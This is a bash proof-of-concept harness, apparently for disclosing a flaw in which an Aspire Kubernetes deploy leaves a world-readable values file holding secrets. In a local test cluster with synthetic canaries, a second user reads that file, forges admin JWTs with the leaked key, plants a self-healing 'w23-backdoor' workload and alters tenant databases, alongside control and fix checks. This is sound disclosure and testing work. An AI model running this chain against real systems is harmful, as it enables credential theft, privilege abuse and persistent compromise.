#!/usr/bin/env bash
# Inert end-to-end chain arm for cell-v23 (synthetic canaries only; no real data, no external services).
# Stage list: shipped AppHost build -> product deploy-prepare artifact (0644) -> controls -> multi-node kind
# cluster (managed-cluster shape: 1 control plane + 2 workers, multi-replica API fleet behind a real nginx
# edge/LB, RBAC's service-account deputy, shared managed Postgres with two tenant databases) -> product real
# deploy through real Helm 4 -> second-uid credential use against the live fleet and services -> owner readback
# -> persistence/redeploy/rotation -> fix-viability control.
set -u
VER="${VER:-17.0.1}"; KVER="${KVER:-$VER}"; CLUSTER="${CLUSTER:-w23a}"
CELL="${CELL:-/tmp/w23}"; TAG="$(printf '%s' "$VER" | tr -c 'a-zA-Z0-9' '_')"
W="$CELL/$TAG-$CLUSTER"; mkdir -p "$W"
source v23r3/lib.sh

CANARY_DB="${CANARY_DB:?CANARY_DB missing}"
CANARY_JWT="${CANARY_JWT:?CANARY_JWT missing}"
CANARY_API="${CANARY_API:?CANARY_API missing}"
ROT_JWT="${ROT_JWT:?ROT_JWT missing}"
ROT_API="${ROT_API:?ROT_API missing}"
TENANT_A_DATA="${TENANT_A_DATA:-CELL-W23-PRODDATA-A}"
TENANT_B_DATA="${TENANT_B_DATA:-CELL-W23-TENANT-B-DATA}"

echo "ARM_VERSION=$VER KUBERNETES_PACKAGE=$KVER CLUSTER=$CLUSTER"
date -u
uname -a
id
echo "UMASK=$(umask)"
echo "DOTNET=$(dotnet --version 2>&1 | head -1)"
echo "HELM=$(helm version --short 2>&1 | head -1)"
echo "KIND=$(kind version 2>&1 | head -1)"
echo "KUBECTL=$(kubectl version --client 2>&1 | head -1)"
echo "PSQL=$(psql --version 2>&1 | head -1)"
echo "NGINX_HOST_IMAGE=nginx:1.27-alpine"
second_uid_setup w23sec

echo "=== STEP 1: shipped-package AppHost build ($VER) ==="
write_apphost "$W/proj" "$VER" "$KVER"
( cd "$W/proj" && dotnet build apphost.csproj -v minimal > build.log 2>&1 )
echo "BUILD_EXIT=$?"
grep -E "Aspire.Hosting" "$W/proj/build.log" | head -4
tail -6 "$W/proj/build.log"
if [ ! -f "$W/proj/bin/Debug/net10.0/apphost.dll" ]; then
  echo "BUILD_FAILED_CHAIN_ABORT=yes"
  echo "ARM_DONE_BUILD_FAILED version=$VER"
  exit 0
fi

echo "=== STEP 2: victim deploy prepare, default output root, default umask 0022 ==="
OUT="$W/proj/aspire-output"; F="$OUT/values.k8s.yaml"
( umask 0022; run_product "$W/proj" "" publish prepare-k8s "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/prepare.log" 2>&1 )
echo "PREPARE_EXIT=$?"
grep -E "Aspire AppHost version|parameter values saved|Successfully generated Kubernetes output" "$W/prepare.log" | sort -u | head -6
if [ -f "$F" ]; then
  stat -c 'OVERRIDE_MODE=%a OVERRIDE_OWNER=%U:%G OVERRIDE_SIZE=%s' "$F"
  stat -c 'OVERRIDE_DIR_MODE=%a' "$OUT"
  echo "OVERRIDE_SHA256=$(sha256sum "$F" | cut -d' ' -f1)"
  echo 'OVERRIDE_CONTENT<<'
  cat "$F"
  echo '>>'
  echo "OVERRIDE_SECRET_LINE_COUNT=$(grep -cE 'dbpassword|jwtsigningkey|apikey' "$F")"
  echo "OVERRIDE_CANARY_DB=$([ "$(grep -c "$CANARY_DB" "$F")" -gt 0 ] && echo yes || echo no)"
  echo "OVERRIDE_CANARY_JWT=$([ "$(grep -c "$CANARY_JWT" "$F")" -gt 0 ] && echo yes || echo no)"
  echo "OVERRIDE_CANARY_API=$([ "$(grep -c "$CANARY_API" "$F")" -gt 0 ] && echo yes || echo no)"
  if sudo -u w23sec test -r "$F"; then echo "SECOND_UID_READABLE=yes"; else echo "SECOND_UID_READABLE=no"; fi
  sudo -u w23sec cat "$F" > "$W/second-uid-copy.txt" 2>/dev/null
  echo "SECOND_UID_CANARY_LINES=$(grep -cE 'CELL-W23' "$W/second-uid-copy.txt" 2>/dev/null)"
else
  echo "OVERRIDE_ABSENT=yes"
fi

echo '--- control: benign publish aggregate only, fresh output root (no deploy prepare) ---'
( umask 0022; run_product "$W/proj" "$CELL/publishonly-$CLUSTER" publish publish "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/publishonly.log" 2>&1 )
echo "PUBLISHONLY_EXIT=$?"
if [ -f "$CELL/publishonly-$CLUSTER/values.k8s.yaml" ]; then echo "PUBLISHONLY_OVERRIDE=present"; else echo "PUBLISHONLY_OVERRIDE=absent"; fi
echo '--- control: repair 0600 / recovery 0644 (same bytes) ---'
cp "$F" "$W/repair-0600.yaml" 2>/dev/null; chmod 600 "$W/repair-0600.yaml"
if sudo -u w23sec test -r "$W/repair-0600.yaml"; then echo "REPAIR_600_SECOND_UID_READABLE=yes"; else echo "REPAIR_600_SECOND_UID_READABLE=no"; fi
chmod 644 "$W/repair-0600.yaml"
if sudo -u w23sec test -r "$W/repair-0600.yaml"; then echo "RECOVERY_644_SECOND_UID_READABLE=yes"; else echo "RECOVERY_644_SECOND_UID_READABLE=no"; fi
echo '--- control: reverse - product prepare under umask 077 ---'
( umask 077; run_product "$W/proj" "$CELL/out-umask077-$CLUSTER" publish prepare-k8s "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/umask077.log" 2>&1 )
echo "UMASK077_EXIT=$?"
stat -c 'UMASK077_MODE=%a' "$CELL/out-umask077-$CLUSTER/values.k8s.yaml" 2>/dev/null
if sudo -u w23sec test -r "$CELL/out-umask077-$CLUSTER/values.k8s.yaml"; then echo "UMASK077_SECOND_UID_READABLE=yes"; else echo "UMASK077_SECOND_UID_READABLE=no"; fi
echo '--- control: hardened 0750 home ancestor blocks an other-group principal ---'
stat -c 'VICTIM_HOME_MODE=%a %U:%G' "$HOME"
( umask 0022; run_product "$W/proj" "$HOME/w23-home-out-$CLUSTER" publish prepare-k8s "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/homeasc.log" 2>&1 )
echo "HOME_ANCESTOR_PREPARE_EXIT=$?"
stat -c 'HOME_ANCESTOR_MODE=%a' "$HOME/w23-home-out-$CLUSTER/values.k8s.yaml" 2>/dev/null
if sudo -u w23sec test -r "$HOME/w23-home-out-$CLUSTER/values.k8s.yaml"; then echo "HOME_ANCESTOR_SECOND_UID_READABLE=yes"; else echo "HOME_ANCESTOR_SECOND_UID_READABLE=no"; fi
echo '--- control: pre-existing 0600 artifact is preserved (product write does not broaden it) ---'
mkdir -p "$CELL/pre600-$CLUSTER"; : > "$CELL/pre600-$CLUSTER/values.k8s.yaml"; chmod 600 "$CELL/pre600-$CLUSTER/values.k8s.yaml"
( umask 0022; run_product "$W/proj" "$CELL/pre600-$CLUSTER" publish prepare-k8s "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/pre600.log" 2>&1 )
echo "PRE600_EXIT=$?"
stat -c 'PRE600_MODE=%a' "$CELL/pre600-$CLUSTER/values.k8s.yaml" 2>/dev/null
if sudo -u w23sec test -r "$CELL/pre600-$CLUSTER/values.k8s.yaml"; then echo "PRE600_SECOND_UID_READABLE=yes"; else echo "PRE600_SECOND_UID_READABLE=no"; fi

echo "=== STEP 3: synthetic images + multi-node kind cluster (managed-cluster shape) ==="
build_images
docker pull -q nginx:1.27-alpine >/dev/null 2>&1
echo "DOCKER_PULL_NGINX_EXIT=$?"
kind_up_multi "$CLUSTER"
kind load docker-image nginx:1.27-alpine --name "$CLUSTER" > "$CELL/kind-load-nginx.log" 2>&1
echo "KIND_LOAD_NGINX_EXIT=$?"
echo "CLUSTER_NODE_COUNT=$(kubectl get nodes --no-headers 2>/dev/null | wc -l)"
echo "CLUSTER_NODE_ROLES=$(kubectl get nodes --no-headers -o custom-columns=NAME:.metadata.name,ROLE:.metadata.labels.node\\.kubernetes\\.io/role --no-headers 2>/dev/null | tr '\n' ';')"
stat -c 'VICTIM_KUBECONFIG_MODE=%a %U:%G' "$HOME/.kube/config" 2>/dev/null
if sudo -u w23sec test -r "$HOME/.kube/config"; then echo "SECOND_UID_KUBECONFIG_READABLE=yes"; else echo "SECOND_UID_KUBECONFIG_READABLE=no"; fi
if sudo -u w23sec bash -c 'KUBECONFIG=/nonexistent kubectl get pods -n default' >/dev/null 2>&1; then echo "SECOND_UID_KUBECTL=yes"; else echo "SECOND_UID_KUBECTL=no"; fi
if sudo -u w23sec bash -c 'KUBECONFIG=/nonexistent helm list -n default' >/dev/null 2>&1; then echo "SECOND_UID_HELM=yes"; else echo "SECOND_UID_HELM=no"; fi

echo "=== STEP 4: victim real deploy: product pipeline -> real Helm 4 -> real multi-node cluster ==="
export KUBECONFIG="$HOME/.kube/config"
( umask 0022; run_product "$W/proj" "" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/deploy.log" 2>&1 )
echo "DEPLOY_EXIT=$?"
grep -E "Aspire AppHost version|Helm release|helm |Deploying|error|failed" "$W/deploy.log" | head -12
tail -8 "$W/deploy.log"
echo '--- helm release ---'
helm list -n default 2>&1 | head -3
echo '--- cluster workloads ---'
kubectl get deploy,svc,secret -n default 2>&1 | head -30
echo '--- multi-replica fleet (scale the api deployment to 2 replicas) ---'
APIDEP="$(kubectl get deploy -o jsonpath='{range .items[*]}{.metadata.name}{"\n"}{end}' 2>/dev/null | grep -i api | head -1)"
DBDEP="$(kubectl get deploy -o jsonpath='{range .items[*]}{.metadata.name}{"\n"}{end}' 2>/dev/null | grep -iE 'db|postgres' | head -1)"
echo "APIDEP=$APIDEP DBDEP=$DBDEP"
kubectl scale deploy "$APIDEP" --replicas=2 >/dev/null 2>&1; echo "SCALE_API_EXIT=$?"
kubectl rollout status deploy "$APIDEP" --timeout=180s 2>&1 | tail -2
kubectl get pods -o wide 2>&1 | head -10
echo '--- override persists after the deploy process exits ---'
if [ -f "$F" ]; then
  stat -c 'AFTER_DEPLOY_MODE=%a AFTER_DEPLOY_SIZE=%s' "$F"
  if sudo -u w23sec test -r "$F"; then echo "AFTER_DEPLOY_SECOND_UID_READABLE=yes"; else echo "AFTER_DEPLOY_SECOND_UID_READABLE=no"; fi
fi
echo '--- live cluster Secret objects equal the leaked plaintext (readback) ---'
kubectl get secrets -n default -o json > "$W/cluster-secrets.json" 2>/dev/null
python3 - "$W/cluster-secrets.json" "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" <<'PY'
import base64, json, sys
try:
    blob = json.dumps(json.load(open(sys.argv[1])))
except Exception:
    blob = ""
for name, canary in [("DBPASS", sys.argv[2]), ("JWTKEY", sys.argv[3]), ("APIKEY", sys.argv[4])]:
    b64 = base64.b64encode(canary.encode()).decode()
    state = "base64" if b64 in blob else ("plaintext" if canary in blob else "absent")
    print(f"CLUSTER_SECRET_{name}_{state.upper()}=yes")
PY

echo "=== STEP 5: edge reverse proxy/LB (real nginx, 2 replicas) + service exposure ==="
NODEIP="$(node_ip)"; echo "NODE_IP=$NODEIP"
API_INFO="$(expose_service 8080 | tail -1)"; echo "API_INFO=$API_INFO"
DB_INFO="$(expose_service 5432 | tail -1)"; echo "DB_INFO=$DB_INFO"
APISVC="${API_INFO%% *}"; APINP="${API_INFO##* }"
DBSVC="${DB_INFO%% *}"; DBNP="${DB_INFO##* }"
echo "API_SERVICE=$APISVC API_NODEPORT=$APINP DB_SERVICE=$DBSVC DB_NODEPORT=$DBNP"
cat > "$W/nginx.conf" <<NGINX
events {}
http {
  upstream api_backend {
    server $APISVC:8080;
  }
  server {
    listen 8080;
    location / {
      proxy_pass http://api_backend;
      proxy_set_header Host \$host;
      proxy_set_header X-Real-IP \$remote_addr;
    }
  }
}
NGINX
kubectl create configmap edge-nginx-conf --from-file=nginx.conf="$W/nginx.conf" >/dev/null 2>&1
echo "EDGE_CONFIGMAP_EXIT=$?"
kubectl create deployment edge-nginx --image=nginx:1.27-alpine >/dev/null 2>&1
echo "EDGE_DEPLOY_CREATE_EXIT=$?"
kubectl patch deployment edge-nginx --type=json -p='[{"op":"add","path":"/spec/template/spec/volumes","value":[{"name":"conf","configMap":{"name":"edge-nginx-conf"}}]},{"op":"add","path":"/spec/template/spec/containers/0/volumeMounts","value":[{"name":"conf","mountPath":"/etc/nginx/nginx.conf","subPath":"nginx.conf"}]}]' >/dev/null 2>&1
echo "EDGE_PATCH_EXIT=$?"
kubectl scale deploy edge-nginx --replicas=2 >/dev/null 2>&1
echo "EDGE_SCALE_EXIT=$?"
kubectl rollout status deploy edge-nginx --timeout=180s 2>&1 | tail -2
kubectl expose deployment edge-nginx --name=edge-svc --type=NodePort --port=8080 --target-port=8080 >/dev/null 2>&1
echo "EDGE_EXPOSE_EXIT=$?"
EDGE_NP="$(kubectl get svc edge-svc -o jsonpath='{.spec.ports[0].nodePort}' 2>/dev/null)"
echo "EDGE_LB_NODEPORT=$EDGE_NP"
EDGE_URL="http://$NODEIP:$EDGE_NP"
for i in 1 2 3 4 5 6 7 8 9 10; do
  C="$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "$EDGE_URL/healthz" 2>/dev/null)"
  [ "$C" = "200" ] && break
  sleep 3
done
echo "EDGE_LB_HEALTH_HTTP=$C"
echo "EDGE_REPLICAS=$(kubectl get deploy edge-nginx -o jsonpath='{.status.readyReplicas}' 2>/dev/null)"
APIHOST="$NODEIP"; APIPORT="$EDGE_NP"; DBHOST="$NODEIP"; DBPORT="$DBNP"
echo "EXTERNAL_API_THROUGH_LB=$EDGE_URL EXTERNAL_DB=$DBHOST:$DBPORT"

echo "=== STEP 5b: service-account deputy authority the deployed api already exercises (RBAC) ==="
NS="$(kubectl get deploy "$APIDEP" -o jsonpath='{.metadata.namespace}' 2>/dev/null)"; NS="${NS:-default}"
APISA="$(kubectl get deploy "$APIDEP" -o jsonpath='{.spec.template.spec.serviceAccountName}' 2>/dev/null)"; APISA="${APISA:-default}"
echo "API_NAMESPACE=$NS API_SERVICE_ACCOUNT=$APISA"
kubectl create role w23-deployer --verb=create,get,list,patch,update --resource=deployments.apps -n "$NS" >/dev/null 2>&1
echo "RBAC_ROLE_EXIT=$?"
kubectl create rolebinding w23-deployer-binding --role=w23-deployer --serviceaccount="$NS:$APISA" -n "$NS" >/dev/null 2>&1
echo "RBAC_BINDING_EXIT=$?"
echo "RBAC_CAN_CREATE_DEPLOYMENTS=$(kubectl auth can-i create deployments --as="system:serviceaccount:$NS:$APISA" -n "$NS" 2>/dev/null)"

echo "=== STEP 6: tenant fixtures in the shared managed Postgres (two tenant databases) ==="
psql_owner() { # $1 dbname, rest args
  local db="$1"; shift
  PGPASSWORD="$CANARY_DB" psql "host=$DBHOST port=$DBPORT user=app dbname=$db connect_timeout=10" "$@"
}
refresh_db_exposure() {
  DB_INFO="$(expose_service 5432 | tail -1)"; DBSVC="${DB_INFO%% *}"; DBNP="${DB_INFO##* }"; DBPORT="$DBNP"
  echo "REFRESHED_DB_SERVICE=$DBSVC DB_NODEPORT=$DBNP"
}
psql_owner appdb -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
echo "DB_SEED_SCHEMA_A_EXIT=$?"
psql_owner appdb -c "INSERT INTO customers(customer, record) VALUES ('synthetic-customer-a','$TENANT_A_DATA');" >/dev/null 2>&1
echo "DB_SEED_TENANT_A_EXIT=$?"
psql_owner appdb -c "CREATE DATABASE tenant_b" >/dev/null 2>&1
echo "DB_CREATE_TENANT_B_EXIT=$?"
psql_owner tenant_b -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
psql_owner tenant_b -c "INSERT INTO customers(customer, record) VALUES ('synthetic-customer-b','$TENANT_B_DATA');" >/dev/null 2>&1
echo "DB_SEED_TENANT_B_EXIT=$?"
echo "DB_TENANT_A_SEEDED_ROWS=$(psql_owner appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "DB_TENANT_B_SEEDED_ROWS=$(psql_owner tenant_b -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"

echo "=== STEP 7: second local uid uses ONLY the leaked 0644 file against the live fleet/services ==="
cp v23r3/attack.sh "$W/attack.sh"; chmod 755 "$W/attack.sh"; chmod -R a+rX "$W" 2>/dev/null
cp v23r3/attack-rotation.sh "$W/attack-rotation.sh"; chmod 755 "$W/attack-rotation.sh"
export CANARY_DB CANARY_JWT CANARY_API ROT_JWT ROT_API TENANT_A_DATA TENANT_B_DATA
attacker_receipts "$F" "$APIHOST" "$APIPORT" "$DBHOST" "$DBPORT" "$W/attack.sh"

echo "=== STEP 8: same-run protected-effect verification (owner sees the attacker's changes) ==="
sleep 20
psql_owner appdb -tAc "SELECT id || '|' || customer || '|' || record FROM customers ORDER BY id" > "$W/after-attack-db-a.txt" 2>&1
echo 'AFTER_ATTACK_DB_TENANT_A_ROWS<<'; cat "$W/after-attack-db-a.txt"; echo '>>'
psql_owner tenant_b -tAc "SELECT id || '|' || customer || '|' || record FROM customers ORDER BY id" > "$W/after-attack-db-b.txt" 2>&1
echo 'AFTER_ATTACK_DB_TENANT_B_ROWS<<'; cat "$W/after-attack-db-b.txt"; echo '>>'
echo '--- attacker-created workload in the live cluster ---'
kubectl get deploy w23-backdoor -o wide 2>&1 | head -3
kubectl get pods -l app=w23-backdoor -o wide 2>&1 | head -4
BACKDOOR_LOG="$(kubectl logs -l app=w23-backdoor --tail=5 2>/dev/null | tr '\n' ' ')"
echo "BACKDOOR_POD_LOG=$BACKDOOR_LOG"
case "$BACKDOOR_LOG" in *EVIL_WORKLOAD_RAN*) echo "BACKDOOR_WORKLOAD_RAN=yes";; *) echo "BACKDOOR_WORKLOAD_RAN=no";; esac
echo "BACKDOOR_DEPLOY_EXISTS=$(kubectl get deploy w23-backdoor -o name 2>/dev/null | wc -l)"
OWNER_TOKEN="$(forge_token "$CANARY_JWT" admin tenant-a)"
echo "OWNER_ADMIN_TENANT_A_HTTP=$(curl -s -o "$W/owner-admin-a.json" -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $OWNER_TOKEN" "$EDGE_URL/api/admin/data")"
echo "OWNER_ADMIN_TENANT_A_BODY=$(cat "$W/owner-admin-a.json" 2>/dev/null)"
OWNER_TOKEN_B="$(forge_token "$CANARY_JWT" admin tenant-b)"
echo "OWNER_ADMIN_TENANT_B_HTTP=$(curl -s -o "$W/owner-admin-b.json" -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $OWNER_TOKEN_B" "$EDGE_URL/api/admin/data")"
echo "OWNER_ADMIN_TENANT_B_BODY=$(cat "$W/owner-admin-b.json" 2>/dev/null)"

echo "=== STEP 9: persistence - victim redeploys the same secrets (normal second deploy) ==="
( umask 0022; run_product "$W/proj" "" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/deploy2.log" 2>&1 )
echo "DEPLOY2_EXIT=$?"
if [ -f "$F" ]; then
  stat -c 'REDEPLOY_OVERRIDE_MODE=%a REDEPLOY_OVERRIDE_SIZE=%s' "$F"
  if sudo -u w23sec test -r "$F"; then echo "REDEPLOY_SECOND_UID_READABLE=yes"; else echo "REDEPLOY_SECOND_UID_READABLE=no"; fi
fi
echo "REDEPLOY_BACKDOOR_DEPLOY_EXISTS=$(kubectl get deploy w23-backdoor -o name 2>/dev/null | wc -l)"
echo "REDEPLOY_BACKDOOR_READY_PODS=$(kubectl get pods -l app=w23-backdoor --no-headers 2>/dev/null | wc -l)"
echo "REDEPLOY_DB_TENANT_A_ROWS=$(psql_owner appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "REDEPLOY_DB_TENANT_B_ROWS=$(psql_owner tenant_b -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
refresh_db_exposure
echo '--- self-healing persistence: delete the attacker workload pod, it is recreated by the controller ---'
kubectl delete pod -l app=w23-backdoor --wait=false >/dev/null 2>&1
echo "BACKDOOR_POD_DELETE_EXIT=$?"
sleep 25
BACKDOOR_LOG2="$(kubectl logs -l app=w23-backdoor --tail=5 2>/dev/null | tr '\n' ' ')"
echo "BACKDOOR_SELF_HEAL_PODS=$(kubectl get pods -l app=w23-backdoor --no-headers 2>/dev/null | wc -l)"
echo "BACKDOOR_SELF_HEAL_LOG=$BACKDOOR_LOG2"
case "$BACKDOOR_LOG2" in *EVIL_WORKLOAD_RAN*) echo "BACKDOOR_SELF_HEAL_RAN=yes";; *) echo "BACKDOOR_SELF_HEAL_RAN=no";; esac

echo "=== STEP 10: persistence - victim rotates the JWT signing key and API key, then redeploys ==="
( umask 0022; run_product "$W/proj" "" publish deploy "$CANARY_DB" "$ROT_JWT" "$ROT_API" > "$W/deploy-rot.log" 2>&1 )
echo "ROTATION_DEPLOY_EXIT=$?"
if [ -f "$F" ]; then
  stat -c 'ROTATION_OVERRIDE_MODE=%a ROTATION_OVERRIDE_SIZE=%s' "$F"
  echo "ROTATION_OVERRIDE_HAS_NEW_JWT=$([ "$(grep -c "$ROT_JWT" "$F")" -gt 0 ] && echo yes || echo no)"
  echo "ROTATION_OVERRIDE_HAS_OLD_JWT=$([ "$(grep -c "$CANARY_JWT" "$F")" -gt 0 ] && echo yes || echo no)"
  echo "ROTATION_OVERRIDE_SHA256=$(sha256sum "$F" | cut -d' ' -f1)"
fi
echo "ROTATION_BACKDOOR_STILL_PRESENT=$(kubectl get deploy w23-backdoor -o name 2>/dev/null | wc -l)"
echo "ROTATION_DB_TENANT_A_ROWS=$(psql_owner appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "ROTATION_DB_TENANT_B_ROWS=$(psql_owner tenant_b -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo '--- the actor re-acquires the rotated secrets from the same product file (still 0644) ---'
if sudo -u w23sec test -r "$F"; then echo "ROTATION_LEAK_SECOND_UID_READABLE=yes"; else echo "ROTATION_LEAK_SECOND_UID_READABLE=no"; fi
sudo -u w23sec bash "$W/attack-rotation.sh" "$F" "$APIHOST" "$APIPORT" "$CANARY_JWT"

echo "=== STEP 11: fix viability - owner-only 0600 chart is still consumed by real Helm and the cluster ==="
rm -rf "$W/fixchart"; cp -r "$OUT" "$W/fixchart" 2>/dev/null
chmod 600 "$W/fixchart/values.k8s.yaml" 2>/dev/null
if sudo -u w23sec test -r "$W/fixchart/values.k8s.yaml"; then echo "FIX600_SECOND_UID_READABLE=yes"; else echo "FIX600_SECOND_UID_READABLE=no"; fi
( cd "$W/fixchart" && helm template production . --namespace default -f values.yaml -f values.k8s.yaml > "$W/render-fix600.yaml" 2>&1 )
echo "RENDER_FIX600_EXIT=$?"
echo "RENDER_FIX600_CANARY_DB=$([ "$(grep -c "$CANARY_DB" "$W/render-fix600.yaml" 2>/dev/null)" -gt 0 ] && echo yes || echo no)"
echo "RENDER_FIX600_CANARY_ROT_JWT=$([ "$(grep -c "$ROT_JWT" "$W/render-fix600.yaml" 2>/dev/null)" -gt 0 ] && echo yes || echo no)"
( cd "$W/fixchart" && helm upgrade --install production . --namespace default --create-namespace --wait -f values.yaml -f values.k8s.yaml > "$W/fix600-deploy.log" 2>&1 )
echo "FIX600_REAL_DEPLOY_EXIT=$?"
tail -3 "$W/fix600-deploy.log"
echo "ARM_DONE version=$VER cluster=$CLUSTER"
